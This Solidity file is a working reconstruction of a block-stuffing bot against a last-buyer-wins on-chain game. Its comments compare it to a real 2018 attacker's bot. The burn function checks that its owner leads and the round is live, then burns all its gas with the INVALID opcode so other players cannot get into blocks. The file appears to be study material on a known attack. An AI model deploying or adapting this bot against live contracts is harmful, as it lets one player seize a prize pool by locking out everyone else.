// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// @notice The two questions the bot asks the game before it acts.
interface IGame {
    function lastBuyer() external view returns (address);
    function roundLive() external view returns (bool);
}

/// @title GasBurner: the attacker's block-stuffing bot
/// @notice Each call to `burn` asks the game two questions: is my owner still
///         the last buyer, and is the round still running? If both are true it
///         destroys all the gas it was given, so the transaction takes up
///         block space and leaves no room for other players. Otherwise it
///         returns at once and costs almost nothing.
/// @dev The real bot (0x18e1...7801) behaved the same way: its 32 calls during
///      the jam failed and used exactly their gas limit, and the same call
///      after the deadline succeeded with 37,633 gas.
contract GasBurner {
    /// @notice The attacker's own account, the one that buys the last key.
    address public immutable beneficiary;

    /// @param _beneficiary Account whose lead the bot protects.
    constructor(address _beneficiary) {
        beneficiary = _beneficiary;
    }

    /// @notice Stuff the block if the attack is still worth paying for.
    /// @param game The game contract to check.
    /// @dev Changes no state, but is deliberately not marked `view`: it must be
    ///      sent as a normal transaction so that it occupies block space. The
    ///      compiler prints a harmless warning about this.
    function burn(address game) external {
        IGame g = IGame(game);
        if (g.lastBuyer() == beneficiary && g.roundLive()) {
            // In 2018 the attacker used assert(), which compiled to the
            // INVALID opcode and consumed all gas. Since Solidity 0.8 assert()
            // refunds unused gas, so the opcode is called directly.
            assembly {
                invalid()
            }
        }
    }
}
